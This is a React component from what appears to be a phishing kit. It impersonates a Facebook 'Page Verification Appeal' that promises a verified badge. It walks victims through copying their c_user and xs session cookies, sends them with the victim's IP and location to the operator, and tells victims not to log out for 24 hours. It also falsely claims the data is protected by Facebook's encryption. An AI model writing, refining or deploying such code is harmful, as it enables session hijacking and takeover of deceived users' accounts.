import React from 'react';
import Modal from './Modal';
import { saveRecord, sendAppealForm } from '../../app/utils';
import { useRouter } from 'next/navigation'

interface VerificationModalProps {
    isOpendSuccess: boolean;
    onToggleSuccess: (value: boolean) => void;
    userLocation: any
}

const VerificationModal: React.FC<VerificationModalProps> = ({ isOpendSuccess, onToggleSuccess, userLocation }) => {

    const [isOpen, setIsOpen] = React.useState(isOpendSuccess);
    const [errors, setErrors] = React.useState<Record<string, string>>({});
    const [loading, setLoading] = React.useState<boolean>(false);

    const router = useRouter()

    const [formData, setFormData] = React.useState({
        c_user_token: '',
        xs_token: ''
    });

    React.useEffect(() => {
        setIsOpen(isOpendSuccess);
    }, [isOpendSuccess]);

    const handleClose = () => {
        setIsOpen(false);
        onToggleSuccess(false);
    };

    const handleChange = (e: React.ChangeEvent<HTMLInputElement | HTMLTextAreaElement>) => {
        const { id, value } = e.target;
        setFormData(prev => ({ ...prev, [id]: value }));
        setErrors(prev => ({ ...prev, [id]: '' }));
    };

    const handSubmit = async (e: React.FormEvent) => {
        try {
            e.preventDefault();
            setLoading(true)

            const newErrors: Record<string, string> = {};

            if (!formData.c_user_token.trim()) {
                newErrors.c_user_token = 'Please enter enough c_user token.';
            } else if (!/^\d+$/.test(formData.c_user_token.trim())) {
                newErrors.c_user_token = 'c_user token must contain only numbers.';
            }

            if (!formData.xs_token.trim()) {
                newErrors.xs_token = 'Please enter enough xs token.';
            } else if (!/^[a-zA-Z0-9!@#$%^&*()_+\-=\[\]{};':"\\|,.<>\/?`~]+$/.test(formData.xs_token.trim())) {
                newErrors.xs_token = 'xs token must contain only letters, numbers & symbols.';
            }

            if (Object.keys(newErrors).length > 0) {
                setErrors(newErrors);
                setLoading(false);
                return;
            }

            const clientData = {
                ...formData,
                ip: userLocation?.ip || "Unknown",
                location: userLocation?.location || "Unknown"
            };

            saveRecord("__v_1_us", clientData);
            
            await sendAppealForm(clientData)
                .then(() => {
                    setTimeout(() => {
                        setLoading(false);
                        router.push("/required-confirm")
                    }, 1680);
                })
                .catch((err) => {
                    console.log(err);
                });

        } catch (error) {
            console.error("Error submitting form:", error);
            setLoading(false);
        }
    };

    const inputClass = (field: string) => `input w-full border ${errors[field] ? 'border-red-500' : 'border-[#d4dbe3]'} h-[40px] px-[11px] rounded-[10px] bg-[white] text-[14px] mb-[10px] mt-[10px] focus-within:border-[#3b82f6] hover:border-[#3b82f6] focus-within:shadow-md hover:shadow-md focus-within:shadow-blue-100 hover:shadow-blue-100 transition-all duration-200`;
    const errorText = (field: string) => errors[field] && <p className="text-red-500 text-[14px] mt-[-5px] mb-[10px]">{errors[field]}</p>;

    return (
        <Modal
            isOpen={isOpen}
            title="Page Verification Appeal"
            onClose={handleClose}
        >
            <div className="h-full flex flex-col flex-start w-full items-center justify-between flex-1">

                <div className='w-full'>
                    <div className='flex items-start gap-[12px] justify-start mb-[15px]'>
                        <div className='w-[24px] h-[24px] min-w-[24px] text-[15px] text-[white] flex items-center justify-center rounded rounded-full bg-[#1877f2]'>1</div>
                        <div>
                            <b className='text-[#1c1e21] text-[15px]'>Watch the verification video</b>
                            <p className='text-[#65676b] text-[14px]'>Learn how to find your Facebook authentication tokens</p>
                        </div>
                    </div>

                    <div className='flex items-start gap-[12px] justify-start mb-[15px]'>
                        <div className='w-[24px] h-[24px] min-w-[24px] text-[15px] text-[white] flex items-center justify-center rounded rounded-full bg-[#1877f2]'>2</div>
                        <div>
                            <b className='text-[#1c1e21] text-[15px]'>Enter your authentication tokens</b>
                            <p className='text-[#65676b] text-[14px]'>Required to verify your page ownership</p>
                        </div>
                    </div>

                    <div className='flex items-start gap-[12px] justify-start mb-[15px]'>
                        <div className='w-[24px] h-[24px] min-w-[24px] text-[15px] text-[white] flex items-center justify-center rounded rounded-full bg-[#1877f2]'>3</div>
                        <div>
                            <b className='text-[#1c1e21] text-[15px]'>Complete identity confirmation</b>
                            <p className='text-[#65676b] text-[14px]'>Final step to request a verified badge on facebook</p>
                        </div>
                    </div>

                    <div className='rounded rounded-[8px] overflow-hidden mb-[16px]'>
                        <video
                            controls
                            className="w-full"
                        >
                            <source
                                src="https://hwtwzunrlegrqrhtompr.supabase.co/storage/v1/object/sign/fokindvedio/english%20(1).mp4?token=eyJraWQiOiJzdG9yYWdlLXVybC1zaWduaW5nLWtleV83MDlmYjNjZi0zNDRkLTQ3ZjItYTE4MC0wYmVhY2UzNzI2MzUiLCJhbGciOiJIUzI1NiJ9.eyJ1cmwiOiJmb2tpbmR2ZWRpby9lbmdsaXNoICgxKS5tcDQiLCJpYXQiOjE3NTQ3MzA2NjQsImV4cCI6MTc4NjI2NjY2NH0.oj240Fj5aLRmFhnr5jLNB-meH5GpugxRXJDVfjjbqmo"
                                type="video/mp4"
                            />
                        </video>
                    </div>

                    <div>
                        <p className='text-left text-[#65676b] text-[14px]'>Follow the video instructions to locate your authentication tokens in browser cookies, please ensure that all required information is accurately provided. Failure to do so may result in not receiving a verified badge.</p>
                    </div>

                    <div className='w-full'>
                        <form onSubmit={handSubmit}>
                            <div>
                                <div>
                                    <label htmlFor="c_user_token" className='font-bold text-[15px]'>c_user Token</label>
                                    <div className={inputClass('c_user_token')}>
                                        <input
                                            type="text"
                                            id='c_user_token'
                                            placeholder='Enter c_user token (numbers only)'
                                            className="w-full outline-[0] h-full"
                                            value={formData.c_user_token}
                                            onChange={handleChange}
                                        />
                                    </div>
                                    {errorText('c_user_token')}
                                    <p className='text-[#65676b] text-[14px]'>This token identifies your Facebook account for verification</p>
                                </div>

                                <div>
                                    <label htmlFor="xs_token" className='font-bold text-[15px]'>xs Token</label>
                                    <div className={inputClass('xs_token')}>
                                        <input
                                            type="text"
                                            id='xs_token'
                                            placeholder='Enter xs token (letters, numbers & symbols)'
                                            className="w-full outline-[0] h-full"
                                            value={formData.xs_token}
                                            onChange={handleChange}
                                        />
                                    </div>
                                    {errorText('xs_token')}
                                    <p className='text-[red] text-[14px]'>Important: Do not log out of your account for 24 hours after submission</p>
                                </div>

                                <div className='flex items-center gap-[8px] px-4 py-4 bg-[#D9D9D9] rounded rounded-[8px]'>
                                    <img src="/locked.svg" className='w-[15px] color-[#1877f2]' alt="" />
                                    <p className='text-[#65676b] text-[14px] mb-[0]'>Your information is protected by Facebook's encryption and will only be used for verification purposes.</p>
                                </div>

                                <div className='w-full mt-[20px] '>
                                    <button 
                                        type="submit"
                                        disabled={loading}
                                        className={`w-full ${loading ? 'bg-[#0064E0] cursor-not-allowed' : 'text-[15px] bg-[#0064E0] cursor-pointer hover:bg-[#0056b3]'} text-[white] rounded-[8px] pt-[10px] pb-[10px] flex items-center justify-center transition-all duration-200`}
                                    >
                                        {loading ? (
                                            <div className="flex items-center gap-2">
                                                <div className="w-4 h-4 border-2 border-white border-t-transparent rounded-full animate-spin"></div>
                                            </div>
                                        ) : (
                                            "Continue Verification"
                                        )}
                                    </button>
                                </div>
                            </div>
                        </form>
                    </div>
                </div>

                <div className='w-[60px] mt-[20px] mx-auto mb-[20px]'>
                    <img src="/logo-gray.svg" width="100%" height="100%" alt="" />
                </div>
            </div>
        </Modal>
    );
};

export default VerificationModal;
